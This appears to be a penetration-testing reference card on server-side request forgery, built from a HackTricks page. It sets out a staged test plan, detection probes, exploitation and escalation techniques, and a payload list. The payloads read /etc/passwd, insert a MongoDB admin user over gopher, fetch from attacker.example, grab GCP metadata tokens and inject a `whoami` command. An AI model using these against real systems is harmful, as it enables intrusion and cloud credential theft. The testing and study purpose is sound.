# SSRF (Server-Side Request Forgery)

`pentesting-web/ssrf-server-side-request-forgery/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/ssrf-server-side-request-forgery/README.md)

> Attacker coerces a server-side app into issuing attacker-chosen requests, reaching internal hosts, cloud metadata, loopback services and non-HTTP protocols for info-leak, RCE and credential theft.

## Fire when you see (fingerprints)
- Parameters taking a URL/host: url=, uri=, dest=, redirect=, path=, feed=, host=, port=, to=, img=, domain=, callback=, webhook_url
- Features that fetch remote content: URL preview/unfurl, image importer, PDF/report generator, favicon/thumbnail fetcher, SSO/OIDC metadata, webhook sender, LESS/CSS compiler
- Server-side analytics logging the Referer header (visits external links)
- Reverse proxy / SNI proxy configs (nginx stream ssl_preread proxy_pass $ssl_preread_server_name)
- mTLS endpoints on Java (AIA CA Issuers fetch during handshake)
- HTML-to-PDF stacks (TCPDF, spipu/html2pdf) rendering user HTML with <img>/<link>
- Reverse proxy accepting absolute-form request line (GET http://host/ HTTP/1.1)
- HTTP/2 front-ends (Envoy allow_connect, Apache mod_proxy_connect) accepting CONNECT
- Filename/path parsers that act as mini-languages (CFITSIO extended filename syntax)
- TURN/WebRTC credentials issued to users (calls/meetings features)
- A fetch/preview/import endpoint that returns a **500 / fetch-error to the client while an OOB callback still arrives** — load-balanced workers split into error-without-fetch and error-while-fetching, so repeat each probe several times before ruling SSRF out; the error *is* the signal, not a dead end


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a server-side fetch exists — a URL/host-taking param (`url=`,`uri=`,`dest=`,`img=`,`webhook_url`,`callback=`…) or a fetch feature (unfurl, image import, HTML-to-PDF, favicon, OIDC metadata, webhook sender, LESS compiler, Referer-logging analytics); point at the exact param/feature · *expect:* the SERVER (not the browser) issues the outbound request · *→* pass: P1 · fail: no server-side fetch, stop.
- [P0.2] stand up a controlled OOB host (Burp Collaborator / interactsh / webhook.site); controlled accounts; proxy on; baseline a legitimate fetch of your OOB URL and record the request the server makes (source IP/ASN, UA, headers).

**P1 · Surface mapping**
- [P1.1] enumerate URL-sinks + fetch-features: every url/uri/dest/redirect/path/feed/host/port/to/img/domain/callback/webhook_url param, and every unfurl/import/resize/PDF/favicon/OIDC/webhook/LESS/Referer surface. One line per distinct shape.
- [P1.2] enumerate proxy/parser surfaces: reverse/SNI proxy (`ssl_preread`), absolute-form acceptance, HTTP/2 CONNECT front-end, Java mTLS AIA CA-Issuers, filename/path-DSL sinks.

**P2 · Detection probes**
- [P2.1] *do:* point each sink at your OOB host; on a hit compare the callback source IP/ASN to target infra · *expect:* HTTP/DNS hit from target ASN = real SSRF; third-party ASN = provider-side (can't reach localhost/RFC1918/metadata); none/browser-origin = not SSRF · *→* pass: P3 (real) · fail: reclassify, stop.
- [P2.2] *do:* time-based oracle — internal IP with an open vs a closed port · *expect:* measurable response-time delta inferring internal reachability (blind) · floor: low volume, no flooding · *→* pass: P3.
- [P2.3] *do:* blind→visible — send a weird 305-310 redirect to trip the fetch wrapper (Assetnote redirect-loop) · *expect:* app dumps the redirect chain + final body · *→* pass: P3.
- [P2.4] *do:* open-proxy probes — absolute-form `GET http://127.0.0.1:8080/ HTTP/1.1` with a bogus Host, and HTTP/2 HEADERS `:method CONNECT :authority 127.0.0.1:22` (+`169.254.169.254:80`) · *expect:* upstream response instead of 400, or `:status 200` (vs `503 + RST_STREAM(CONNECT_ERROR)` = closed) = open forward proxy · *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* deterministic one-variable confirm — the same request to an external control (OOB, fires) vs an internal host (`127.0.0.1` / `169.254.169.254`), host the only changed variable · *expect:* an internal-only signal (OOB-absence + distinct body/latency/error) not reproducible from outside → the server reaches internal space · *→* pass: P4.

**P4 · Exploitation ladder** (floor-bounded; operator-fires)
- [P4.1] *do:* hit one internal service's `/healthz` or `/version` · *expect:* an internal response body or a distinctive internal error · stop at reachability proof.
- [P4.2] *do:* protocol read — `file:///etc/passwd` or one internal GET · *expect:* file/service content returned · floor: one record, redact, stop.
- [P4.3] *do:* gopher to one internal TCP service crafted with Gopherus (MySQL/Redis/FastCGI…) — a single benign read · *expect:* the service speaks back · floor: NO destructive writes (no FLUSHALL/DROP), operator-fires + approval.

**P5 · Escalation & chaining**
- [P5.1] *do:* cloud metadata `169.254.169.254` → fetch ONE IAM cred/token (GCP needs `Metadata-Flavor: Google`, inject via CR/LF or gopher) · *expect:* one token in the response · floor: one redacted cred as proof, do NOT use it for lateral movement, stop.
- [P5.2] DoS rungs (many sessions pulling heavy files; Java AIA `file:///dev/urandom` pinning a core) — DESTRUCTIVE, reference-only: at low volume prove the rate/size limit is MISSING and STOP at the trend; never degrade availability.
- [P5.3] chains — cloud-ssrf.md (metadata), url-format-bypass.md (allowlist bypass via open redirect / `@`,`;@`,`*@`,dotless-hex), spring-actuators.md (`;@`), server-side-xss-dynamic-pdf.md (PDF JS → SSRF), cors-bypass.md (DNS rebinding). Pivot condition named per target.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: OOB logs showing the request originating from target infra + external-vs-internal baselines + raw req/resp + timing samples + screenshot/HAR. Run the 8-gate. Severity = demonstrated ceiling (blind-OOB vs internal-read vs metadata-cred) — do not inflate a blind DNS-only hit to RCE.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (egress filter, SSRF allowlist, provider-side origin) + evidence ref to this card's `## Live results` and engagement memory — refutations first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a unique-token OOB callback (DNS or HTTP) arriving from the TARGET's egress IP/ASN (not the browser's) fired by the fetch param/feature ONLY — proving the SERVER issued the attacker-chosen request (blind still confirmed); internal reach is confirmed by a one-variable differential — the same request to an external control (OOB fires) vs an internal host (`127.0.0.1`/`169.254.169.254`), host the only changed variable, producing an internal-only body/latency/error not reproducible from outside. A third-party-ASN callback is provider-side (can't reach localhost/RFC1918/metadata); a browser-origin hit is not SSRF.
- **Success shapes:** OOB DNS+HTTP from the egress IP (blind); internal open-vs-closed-port timing delta; blind→visible 305-310 redirect-loop (Assetnote) dumping the chain + final body; open forward-proxy — absolute-form `GET http://127.0.0.1:8080/ HTTP/1.1` returns upstream (not 400), HTTP/2 `HEADERS :method CONNECT :authority 127.0.0.1:22` returns `:status 200` (vs `503` + `RST_STREAM(CONNECT_ERROR)` = closed); protocol read `file:///etc/passwd` / one gopher internal read; cloud-metadata `169.254.169.254` (GCP needs `Metadata-Flavor: Google` via CR/LF or gopher) returning one token; SNI / Java-AIA / CFITSIO handshake-or-parse-time fetches. An egress-firewalled host returning no internal body is outbound-only, not a negative for the OOB primitive.
- **Benign proof (floor):** one OOB token OR one internal `/healthz`/`/version` banner then STOP; at most ONE redacted metadata/cred line if reached — do NOT enumerate it or use it for lateral movement; gopher = a single benign read, NO destructive write (no `FLUSHALL`/`DROP`); DoS rungs (heavy-file pulls, AIA `file:///dev/urandom`) are reference-only — show the limit is missing and stop, never degrade availability.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: SSRF to a blocked/no-response host = Low; outbound-only DNS/HTTP callback = Medium; internal service reached with a meaningful response = High; cloud metadata / internal admin reached + privileged data returned = Critical. A blind SSRF is often a carrier — rate by the deepest proven downstream sink (parser/deserializer/thumbnailer), not the DNS hit.
- **Fallback:** clean deterministic oracle (unique-token OOB from the egress IP; external-vs-internal response/timing differential; HTTP/2 `:status 200` vs `RST_STREAM(CONNECT_ERROR)`).

**Dedup:** per-input · key = each fetcher sink (host + route-template + the URL/host parameter) reaching a restricted address is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Capture an out-of-band interaction first: Burp Collaborator, interactsh, webhook.site, pingb, canarytokens, requestrepo — point the fetch at your OOB host and watch for HTTP/DNS hit
- Burp plugin Collaborator Everywhere to surface Referer-header SSRF across the app
- Time-based oracle: measure response time to infer whether an internal resource exists/port is open
- Blind-to-visible: send 305-310 weird redirect codes to trip app wrappers into dumping the full redirect chain + final body (Assetnote redirect-loop technique)
- HTTP/2 CONNECT probe: HEADERS frame with only :method CONNECT and :authority 127.0.0.1:22 (and internal ranges, 169.254.169.254:80); :status 200 = reachable, 503 + RST_STREAM(CONNECT_ERROR) = closed
- Absolute-URL proxy probe: GET http://127.0.0.1:8080/ HTTP/1.1 with bogus Host — upstream response instead of 400 = open forward proxy
- For filename-DSL sinks: test whether parser accepts scheme prefixes, outfile/redirection clauses, selectors, filters, CR/LF


## Exploitation
- Whitelist bypass via open redirect on the same domain (server follows redirect to internal resource)
- Protocol abuse: file:// (/etc/passwd), dict://, sftp://, tftp://, ldap://, gopher:// (arbitrary TCP to any service), smtp on localhost:25 to leak internal domain
- Gopher to talk to internal TCP services (MySQL, PostgreSQL, FastCGI, Redis, Zabbix, Memcache, Java RMI, MongoDB, WinRM/WSMan) — craft with Gopherus / remote-method-guesser
- SNI proxy abuse: put internal.host.com in TLS SNI (openssl s_client -servername) to route to arbitrary backend
- Java mTLS AIA CA Issuers: client cert embeds attacker AIA URI, server dereferences it during handshake before any HTTP logic (needs -Dcom.sun.security.enableAIAcaIssuers=true)
- LESS @import (inline) server-side compiler fetches and embeds remote resource
- HTML-to-PDF: inject <img>/<link href> pointing at internal/loopback/metadata; PDF worker resolves them server-side (blind SSRF gadget)
- HTTP-parser inconsistencies: Flask @evildomain.com (username trick), Spring Boot ;@evil.com/url, PHP *@0xa9fea9fe/ (dotless-hex IP)
- Open forward-proxy via absolute-form request line and HTTP/2 CONNECT stream tunnelling (parallel internal scanning)
- CFITSIO filename DSL: http:// prefix + outfile (/path) persists fetched bytes locally; CR/LF to inject Metadata-Flavor header for GCP metadata; root:// write backend for exfil
- Command injection via backtick in URL param: url=http://x.collab.net?`whoami`
- PDF renderers execute JS supplied in the document (server-side XSS → SSRF)


## Escalation
- Cloud metadata: 169.254.169.254 (AWS/GCP/Azure) → IAM creds/tokens; GCP needs Metadata-Flavor: Google header (inject via CR/LF or gopher)
- Gopher → full RCE against internal services (e.g. WinRM/WSMan SOAP ExecuteShellCommand payload, Redis, FastCGI)
- SSRF → DoS: many sessions downloading heavy files; Java AIA file:///dev/urandom pins a CPU core
- DNS rebinding + TLS session ID/ticket to make a bot attack its own localhost services (memcache:11211) — TLS-poison tool
- Blind→full-read via absolute-URL open proxy streaming internal responses back
- Chain with upload endpoints as a pivot to reach intra-host services
- **Delivery-vector, not endpoint:** a blind SSRF with no client-visible output still matters as a *carrier*. Enumerate every sink the fetched bytes reach (image/SVG/XML/PDF parser, deserializer, thumbnailer), pivot the fetched-content class to *that* parser's card, and rate severity by the **deepest proven sink** — the SSRF is often just the way in. The same sink usually has a **direct-upload twin**; test both routes to the pipeline.


## Bypasses
- Open redirect on trusted domain to escape whitelist
- curl URL globbing to bypass WAF path filters (file:///app/{.}./{.}./{...})
- HTTP parser inconsistencies (@ , ;@ , *@ , dotless-hex IPs)
- CR/LF header injection inside filename-derived requests
- 305-310 redirect codes to defeat response-format gating in blind SSRF
- url-format-bypass.md (separate HackTricks page) for whitelisted-domain bypass compilation


## Payloads
```
file:///etc/passwd
dict://host:port/d:word:db:n
gopher://127.0.0.1:25/xHELO%20localhost%250d%250aMAIL%20FROM...
gopher://0.0.0.0:27017/_<hex MongoDB insert admin user>
openssl s_client -connect target:443 -servername internal.host.com -crlf
GET ;@evil.com/url HTTP/1.1 (Spring) / GET @evil.com/ (Flask) / GET *@0xa9fea9fe/ (PHP)
GET http://127.0.0.1:8080/ HTTP/1.1\r\nHost: whatever (absolute-form open proxy)
HTTP/2 HEADERS :method CONNECT :authority 127.0.0.1:22
https://attacker.example/payload(/var/www/html/grabbed.bin) (CFITSIO outfile)
$'http://169.254.169.254/computeMetadata/v1/.../token HTTP/1.1\nMetadata-Flavor: Google\nfoo:(/tmp/gcp-token.txt)'
url=http://x.burpcollaborator.net?`whoami`
<img src="http://127.0.0.1:8080/healthz"><link rel=stylesheet href="http://10.0.0.5/admin"> (HTML-to-PDF)
```


## Tools
- Burp Collaborator
- interactsh
- webhook.site / requestrepo / canarytokens / pingb
- Collaborator Everywhere (Burp)
- Gopherus
- remote-method-guesser
- SSRFMap
- SSRF Proxy (bcoles)
- Singularity of Origin (DNS rebinding)
- HTTP2-CONNECT-Tunnel (fl0mb)
- TLS-poison (jmdx)
- JDumpSpider / VisualVM (for heap creds post-SSRF)


## Notes
- Blind SSRF only reliably exploits well-known vulns since response is unseen — lean on OOB, timing, and status-code tricks
- Source-review angle (CVE-2024-28110 cloudevents-go): SDK constructed with WithRoundTripper mutated shared http.DefaultClient, leaking creds to unrelated requests — trace transport/credential ownership; require an actual shared-instance path before claiming exposure
- Treat filename/path parsers as SSRF-capable interpreters, not safe file opens
- Mitigation signals: fits_open_diskfile/datafile literal-path APIs, Vary handling, network-sandboxed renderers


## Diagrams to review (not in text)
- `../../images/image (1201).png` — Spring Boot proxy code vulnerable to the ';@' pathname-interpretation SSRF; look at how the request path is parsed/forwarded to confirm the matrix-parameter (;) then @-host injection point
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1201).png


## Related
- cors-bypass.md (DNS rebinding for CORS/SOP bypass)
- ssrf-server-side-request-forgery/url-format-bypass.md
- ssrf-server-side-request-forgery/cloud-ssrf.md
- network-services-pentesting/pentesting-web/spring-actuators.md (Spring ;@ SSRF)
- network-services-pentesting/pentesting-web/wsgi.md (uWSGI gopher)
- network-services-pentesting/3478-pentesting-turn.md
- xss-cross-site-scripting/server-side-xss-dynamic-pdf.md
- file-inclusion/README.md (HTML-to-PDF path traversal)



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Wget file upload SSRF trick (../file-upload/index.html#wget-file-upload-ssrf-trick) — RAW links it as its own SSRF primitive (abusing a server-side `wget` fetch via file upload); card has no mention. Add a one-line pointer under Exploitation.
- SSRF PHP Functions page (php-ssrf.md) — RAW points to a dedicated list of vulnerable PHP and WordPress functions (e.g. functions that trigger server-side fetches, WP pingback/XML-RPC SSRF). Card only has the generic PHP open-proxy *@dotless-hex trick, not the vulnerable-function family. Add a pointer to php-ssrf / WordPress pingback SSRF.
